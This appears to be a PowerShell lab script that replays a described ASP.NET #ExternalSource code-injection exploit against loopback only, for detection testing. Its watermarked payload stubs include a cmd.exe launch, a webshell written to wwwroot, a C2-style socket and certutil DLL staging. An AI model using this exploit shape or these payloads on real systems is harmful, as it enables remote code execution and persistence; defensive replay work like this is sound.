# probe-nemesiis.ps1 — DE-FANGED NemesIIS (CVE-2026-142748) probe, scenario E (issue #35).
# SBOB-DEMO: the pre-auth RCE is the #ExternalSource code-injection into the
# classic ASP.NET dynamic-compilation pipeline (patched 2026-12-08, KEV
# 2026-12-09). This replay targets ONLY http://127.0.0.1/ in the disposable lab
# container and injects a watermarked marker payload per behavior leg.
# HARD RULE (TDS §4): any non-loopback target or any non-loopback socket in
# the injected payload fails the run.
param(
  [Parameter(Mandatory = $true)][ValidateSet('b1-shell', 'b2-webshell', 'b3-c2', 'b4-staging')]
  [string]$Leg,
  [string]$Target = 'http://127.0.0.1/',
  [string]$OutMarker = 'C:\sbob-lab\probe-marker.txt'
)
$ErrorActionPreference = 'Stop'

# --- safety gate 1: loopback-only target -------------------------------------
if ($Target -notmatch '^http://127\.0\.0\.1(:\d+)?/') {
  throw "SAFETY (TDS §4): exploit probe refused non-loopback target '$Target'"
}

# --- watermarked payload stubs (one per behavior leg; all loopback/local) ----
$payloads = @{
  'b1-shell'   = 'System.Diagnostics.Process.Start("cmd.exe", "/c echo SBOB-DEMO-b1 > C:\\sbob-lab\\b1.txt");'
  'b2-webshell'= 'System.IO.File.WriteAllText("C:\\inetpub\\wwwroot\\shell.aspx", "<%-- SBOB-DEMO b2 watermark, loopback-only --%>");'
  'b3-c2'      = '$c = New-Object System.Net.Sockets.TcpClient("127.0.0.1", 8443); $c.Close();'
  'b4-staging' = 'System.Diagnostics.Process.Start("certutil.exe", "-urlcache -f http://127.0.0.1/stage.dll C:\\Windows\\Temp\\stage.dll");'
}
$payload = $payloads[$Leg]
if ($payload -match '(?i)https?://(?!127\.0\.0\.1)') {
  throw "SAFETY (TDS §4): payload contains a non-loopback URL"
}

# --- the exploit request: #ExternalSource directive in the page source -----
# (shape per the public slcyber.io NemesIIS write-up; defanged payload above)
$body = @"
<%@ Page Language="C#" %>
<%@ Import Namespace="System" %>
<!--#ExternalSource file="C:\sbob-lab\payload.inc" -->
<html><body>SBOB-DEMO probe</body></html>
"@
# ASP.NET compiles the injected source; our payload.inc carries the stub.
$payloadInc = "// SBOB-DEMO watermark (scenario E, issue #35) — loopback/local only\n" +
  "void Page_Load() { $payload }\n"
$payloadInc | Set-Content -Path 'C:\sbob-lab\payload.inc' -Encoding UTF8

Write-Host "SBOB-DEMO probe leg=$Leg target=$Target (loopback-only, defanged)"
try {
  $resp = Invoke-WebRequest -Uri $Target -Method POST -Body $body -ContentType 'text/aspx' -UseBasicParsing -TimeoutSec 15
  Write-Host "probe HTTP $($resp.StatusCode)"
} catch {
  # a 500 from dynamic compilation is the expected exploit-path signal; the
  # injected payload still ran inside w3wp. Record and continue.
  Write-Host "probe HTTP error (expected on exploit path): $($_.Exception.Message)"
}
Start-Sleep -Seconds 2
if (Test-Path $OutMarker) { Write-Host "marker written: $(Get-Content $OutMarker -Raw)" }
